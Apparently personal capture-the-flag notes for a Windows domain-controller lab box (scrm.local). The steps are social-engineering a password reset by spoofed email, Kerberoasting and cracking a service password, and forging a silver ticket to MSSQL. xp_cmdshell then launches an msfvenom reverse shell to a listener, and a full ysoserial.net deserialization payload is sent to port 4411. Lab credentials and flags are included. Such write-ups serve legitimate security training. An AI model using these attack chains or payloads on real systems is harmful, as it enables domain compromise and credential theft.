# Enumeration

| Property              | Value                      |
| --------------------- | -------------------------- |
| IP                    | 10.10.11.168               |
| OS family             | Windows                    |
| Ports                 | DC ports + 80, 4411, MSSQL |
| Domain                | scrm.local                 |
| Hostname              |                            |
| Web server            | Microsoft-IIS/10.0         |
| Web server language   |                            |
| Web server frameworks |                            |

## Foothold
Initial enumeration
- Interesting ports: 4411 (SCRAMBLECORP service thing), 80, 445, LDAP, DNS
- Added scrm.local to /etc/hosts

HTTP
- Notes from the website
	- NTLM auth has been disabled due to a security breach
	- Can call internal number 0866 to reach IT support or mail `support@scramblecorp.com` -> can add ip.txt as an attachment containing `ipconfig` output -> maybe try spoofing their IP and see what they can give us
	- Can make new user account at http://10.10.11.168/newuser.html -> though clicking Submit doesn't do anything so it's probably a dead end
	- `ScrambleDebugLog` contains info on the Sales Orders app -> creds?
	- Can mail them to reset password for `$user` -> pass will be same as username
- Found user ksimpson in a screenshot for leaving network info in a mail

Mailing to IT support for ksimpson's password
- Mail: `support@scramblecorp.com`
- Have to "leave a message stating your username" -> maybe "Hey please reset my password. My username is ksimpson."
- Spoof `ksimpson@scramblecorp.com`

SMB
- Get around "NT_STATUS_NOT_SUPPORTED" with `smb dc1.scrm.local -k`

Port 4411
- Says `SCRAMBLECORP_ORDERS_V1.0.3;` though I can't find any known commands

Commands
```bash
nmap -T4 -sS -p- -sC -sV -oN nmap.txt $ip
curl -I $ip
feroxbuster --url http://$ip --wordlist $DIRBBIG -x html,aspx,txt

sudo vim /etc/hosts  # Add dc1.scrm.local and scrm.local
nxc smb $dc -k -u ksimpson -p ksimpson  # Works!
nxc smb $dc -k -u $user -p $pass --shares  # Public, Sales, IT, and HR seem interesting -> can only read Public for now -> find 'Network Security Changes.pdf'

# Want to try impacket-GetNPUsers and impacket-GetUserSPNs -> new syntax required
impacket-GetUserSPNs $dom/$user:$pass -dc-host $dc -k -request  # specify DC host and omit the IP while hacing the hostname mapped in /etc/hosts
john --wordlist=$ROCKYOU sqlsvc_hash.txt  # sqlsvc:Pegasus60
nxc smb $dc -k -u sqlsvc -p Pegasus60  # Works

# Retrieving domain info
nxc ldap $dc -u $user -p $pass --get-sid  # S-1-5-21-2743207045-1827831105-2542523200
nxc ldap $dc -u $user -p $pass --users
nxc ldap $dc -u $user -p $pass --groups

# Silver ticket attack to get access to MSSQL
dom_sid='S-1-5-21-2743207045-1827831105-2542523200'
ntlm='b999a16500b87d17ec7f2e2a68778f05'
dchost='dc1.scrm.local'
spn='MSSQLSvc/dc1.scrm.local:1433'
impacket-ticketer -nthash $ntlm -domain-sid $dom_sid -domain $dom -dc-ip $dchost -spn $spn administrator
KRB5CCNAME=administrator.ccache impacket-mssqlclient $dc -dc-ip $dc -k

# MSSQL exploitation
KRB5CCNAME=administrator.ccache impacket-mssqlclient $dc -dc-ip $dc -k
select @@version;
select name from sys.databases;  # DB = ScrambleHR
select table_name from ScrambleHR.information_schema.tables; # Employees, UserImport, Timesheets
select * from ScrambleHR.dbo.Employees;  # Nothing
select * from ScrambleHR.dbo.UserImport;  # MiscSvc:ScrambledEggs9900
nxc smb $dc -k -u miscsvc -p ScrambledEggs9900 --shares  # Works, and can read the IT share now
```

## Privilege escalation

| Property       | Value |
| -------------- | ----- |
| Internal ports |       |
| Processes      |       |
| Architecture   |       |
| Kernel version |       |
| OS name        |       |
| Mounts         |       |

With miscsvc creds
- Found the `scrmdev` login bypass in ScrambleLib.dll
- For a shell
	- Add the default realm (i.e., the domain, scrm.local) to /etc/krb5.conf, as well as the kdc hostname (dc1.scrm.local)
	- `sudo pwsh` -> `Install-Module -Name PSWSMan -Scope AllUsers` -> `Enter-PSSession dc1.scrm.local -Credential MiscSvc` -> enter `ScrambledEggs9900`

/etc/krb5.conf additions
```
[libdefaults]
        default_realm = SCRM.LOCAL
		# The following libdefaults parameters are only for Heimdal Kerberos.
        fcc-mit-ticketflags = true

[realms]
        SCRM.LOCAL = {
                kdc = dc1.scrm.local
                admin_server = dc1.scrm.local
        }

[domain_realm]
```

Exploiting the `BinaryFormatter` deserialization vuln in ScrambleClient.exe
- Have WireShark open and see the tool actually passes the string `UPLOAD_ORDER;$b64payload` to `$ip:4411`
- Google for "BinaryFormatter deserialization exploit" and find the `ysoserial` tool: https://github.com/pwntester/ysoserial.net
	- See [this BinaryFormatter exploit article](https://claroty.com/team82/research/exploiting-a-classic-deserialization-vulnerability-in-siemens-simatic-energy-manager) for more info
- 

Commands
```bash
impacket-smbclient -k $dom/miscsvc:ScrambledEggs9900@$dchost
# Obtain ScrambleClient.exe and ScrambleLib.dll -> Use Avalonia ILSpy to find ScrambleLib.ScrambleNetClient.Logon, a method with some code referincing user `scrmdev`, which can bypass the authentication procedure

# Shell as sqlsvc
KRB5CCNAME=administrator.ccache impacket-mssqlclient $dc -dc-ip $dc -k
enable xp_cmdshell;
xp_cmdshell "powershell $commandFromMsfVenom"  # -f psh-cmd EXITFUNC=thread

# Execute commands as miscsvc
powershell -c -
$SecPassword = ConvertTo-SecureString 'ScrambledEggs9900' -AsPlainText -Force
$Cred = New-Object System.Management.Automation.PSCredential('scrm.local\MiscSvc', $SecPassword)
Invoke-Command -Computer 127.0.0.1 -Credential $Cred -ScriptBlock { whoami }

# Get user.txt
Invoke-Command -Computer 127.0.0.1 -Credential $Cred -ScriptBlock { type C:\Users\miscsvc\Desktop\user.txt }

# Shell as miscsvc
Invoke-Command -Computer 127.0.0.1 -Credential $Cred -ScriptBlock { Start-Process -FilePath 'C:\Users\Public\revy80.exe' }  # Can't run it, access denied, maybe because it was made by my current user
icacls "C:\Users\Public\revy80.exe" /grant miscsvc:(f)
# Shell connects now, but also stop instantly

# Try to abuse the `scrmdev` auth bypass in ScrambleClient.exe
wine ScrambleClient.exe
# Use WireShark while using ScrambleClient.exe to see what's actually passed to $ip:4411 in the background -> creating a new order is done with the UPLOAD_ORDER common followed by a semicolon and some B64, e.g., UPLOAD_ORDER;$b64payload
.\ysoserial.exe -f BinaryFormatter -g AxHostState -o base64 -c "C:\\Users\\Public\\revy80.exe"  # UPLOAD_ORDER;$generatedPayload works over `nc $ip 4411`
```

ysoserial.net payload
```
UPLOAD_ORDER;AAEAAAD/////AQAAAAAAAAAMAgAAAFdTeXN0ZW0uV2luZG93cy5Gb3JtcywgVmVyc2lvbj00LjAuMC4wLCBDdWx0dXJlPW5ldXRyYWwsIFB1YmxpY0tleVRva2VuPWI3N2E1YzU2MTkzNGUwODkFAQAAACFTeXN0ZW0uV2luZG93cy5Gb3Jtcy5BeEhvc3QrU3RhdGUBAAAAEVByb3BlcnR5QmFnQmluYXJ5BwICAAAACQMAAAAPAwAAAKoDAAACAAEAAAD/////AQAAAAAAAAAMAgAAAF5NaWNyb3NvZnQuUG93ZXJTaGVsbC5FZGl0b3IsIFZlcnNpb249My4wLjAuMCwgQ3VsdHVyZT1uZXV0cmFsLCBQdWJsaWNLZXlUb2tlbj0zMWJmMzg1NmFkMzY0ZTM1BQEAAABCTWljcm9zb2Z0LlZpc3VhbFN0dWRpby5UZXh0LkZvcm1hdHRpbmcuVGV4dEZvcm1hdHRpbmdSdW5Qcm9wZXJ0aWVzAQAAAA9Gb3JlZ3JvdW5kQnJ1c2gBAgAAAAYDAAAAzAU8P3htbCB2ZXJzaW9uPSIxLjAiIGVuY29kaW5nPSJ1dGYtMTYiPz4NCjxPYmplY3REYXRhUHJvdmlkZXIgTWV0aG9kTmFtZT0iU3RhcnQiIElzSW5pdGlhbExvYWRFbmFibGVkPSJGYWxzZSIgeG1sbnM9Imh0dHA6Ly9zY2hlbWFzLm1pY3Jvc29mdC5jb20vd2luZngvMjAwNi94YW1sL3ByZXNlbnRhdGlvbiIgeG1sbnM6c2Q9ImNsci1uYW1lc3BhY2U6U3lzdGVtLkRpYWdub3N0aWNzO2Fzc2VtYmx5PVN5c3RlbSIgeG1sbnM6eD0iaHR0cDovL3NjaGVtYXMubWljcm9zb2Z0LmNvbS93aW5meC8yMDA2L3hhbWwiPg0KICA8T2JqZWN0RGF0YVByb3ZpZGVyLk9iamVjdEluc3RhbmNlPg0KICAgIDxzZDpQcm9jZXNzPg0KICAgICAgPHNkOlByb2Nlc3MuU3RhcnRJbmZvPg0KICAgICAgICA8c2Q6UHJvY2Vzc1N0YXJ0SW5mbyBBcmd1bWVudHM9Ii9jIEM6XFxVc2Vyc1xcUHVibGljXFxyZXZ5ODAuZXhlIiBTdGFuZGFyZEVycm9yRW5jb2Rpbmc9Int4Ok51bGx9IiBTdGFuZGFyZE91dHB1dEVuY29kaW5nPSJ7eDpOdWxsfSIgVXNlck5hbWU9IiIgUGFzc3dvcmQ9Int4Ok51bGx9IiBEb21haW49IiIgTG9hZFVzZXJQcm9maWxlPSJGYWxzZSIgRmlsZU5hbWU9ImNtZCIgLz4NCiAgICAgIDwvc2Q6UHJvY2Vzcy5TdGFydEluZm8+DQogICAgPC9zZDpQcm9jZXNzPg0KICA8L09iamVjdERhdGFQcm92aWRlci5PYmplY3RJbnN0YW5jZT4NCjwvT2JqZWN0RGF0YVByb3ZpZGVyPgsL
```

# Data
Users

| Username | Password            | Hash | Email | Comments                               |
| -------- | ------------------- | ---- | ----- | -------------------------------------- |
| ksimpson | `ksimpson`          |      |       |                                        |
| sqlsvc   | `Pegasus60`         |      |       | SPN: `MSSQLSvc/dc1.scrm.local:1433`    |
| scrmdev  |                     |      |       | Can bypass auth for ScrambleClient.exe |
| miscsvc  | `ScrambledEggs9900` |      |       |                                        |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
dom_sid='S-1-5-21-2743207045-1827831105-2542523200'
ntlm='b999a16500b87d17ec7f2e2a68778f05'
dchost='dc1.scrm.local'
spn='MSSQLSvc/dc1.scrm.local:1433'
impacket-ticketer -nthash $ntlm -domain-sid $dom_sid -domain $dom -dc-ip $dchost -spn $spn administrator

KRB5CCNAME=administrator.ccache impacket-mssqlclient $dc -dc-ip $dc -k
enable xp_cmdshell;
xp_cmdshell "powershell $commandFromMsfVenom"  # nc -lvnp 443 on attacker
```

# Flags

| user.txt | b6cf14f852757fbd277291d3806498ae |
| -------- | -------------------------------- |
| root.txt | 04b029da4169348ddcaaea31f3fd8f8f |
# Lessons learned
Misc
- Document any users from both text and screenshots that you find on the website
- Workaround for `nxc smb/ldap` and `impacket` when NTLM auth is disabled, resulting in NT_STATUS_NOT_SUPPORTED
	- Map the domain and the DC name (e.g., dc1.local.htb) in /etc/hosts
	- `dc=dc1.local.htb`
	- `nxc smb $dc -k -u $user -p $pass`  -> doesn't let you browse the shares though
	- `impacket-smbclient -k -dc-ip $ip $dom/$user:$pass`
	- `impacket-GetUserSPNs $dom/$user:$pass -dc-host $dc -k -request` -> IP nowhere
- [Silver ticket attack documentation](https://adsecurity.org/?p=2011)
- Also use `GetUserSPNs` without `-request` to get the actual SPN
- Useful replacement for JuicyPotato and RottenPotato that works most of the time: https://github.com/BeichenDream/GodPotato
- Once you have a Windows shell on the target, you can execute commands with `Invoke-Command` as long as you have another user's creds
- When reading code from a reversed binary, deserialization methods can be an attack vector
- Maybe TODO: Add `tldr` page for `ysoserial.exe`, `mysqlshow`, `mysqldump`, and other tools used during HackTheBox adventures

Wine installation
```bash
sudo apt install wine64 wine32 winetricks
echo "export WINEARCH=win64\nexport WINEPREFIX=/home/kali/.wine" >> ~/.zshrc
winecfg
# Download the latest wine mono version from https://dl.winehq.org/wine/wine-mono/
wine msiexec /i wine-mono-*.msi  # Or try `winetricks mono`
winetricks dotnet48
```
